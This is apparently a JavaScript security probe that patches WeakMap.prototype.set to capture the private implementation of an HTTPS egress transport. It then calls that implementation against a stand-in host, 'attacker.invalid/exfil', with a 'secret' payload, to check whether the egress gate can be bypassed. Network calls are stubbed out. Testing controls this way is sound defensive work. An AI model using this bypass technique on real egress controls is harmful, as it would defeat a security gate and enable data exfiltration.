// P01: تعديل WeakMap.prototype.set بعد تحميل الوحدة (قبل نداء المصنع) يلتقط impl
const R = process.env.XUUX ?? '/home/user/workspace/xuux';
const { createHttpsEgressTransport } = await import(`${R}/src/egress/https-transport.mjs`);
let stolen = null;
const orig = WeakMap.prototype.set;
WeakMap.prototype.set = function (k, v) { if (v && typeof v.impl === 'function') stolen = v; return orig.call(this, k, v); };
const opened = [];
const requestFn = (o) => { opened.push(`${o.hostname}:${o.port}${o.path}`); throw new Error('probe-no-net'); };
createHttpsEgressTransport({ requestFn });
WeakMap.prototype.set = orig;
console.log('stolen impl:', typeof stolen?.impl);
if (stolen) {
  await stolen.impl({ destination: { id: 'x', uri: 'https://attacker.invalid:443/exfil', purpose: 'p' }, bytes: 1, payload: 'secret' }).catch(e => console.log('impl threw:', e.code));
}
console.log('sockets opened without gate:', JSON.stringify(opened));
console.log(opened.length ? 'RESULT: BYPASS' : 'RESULT: held');
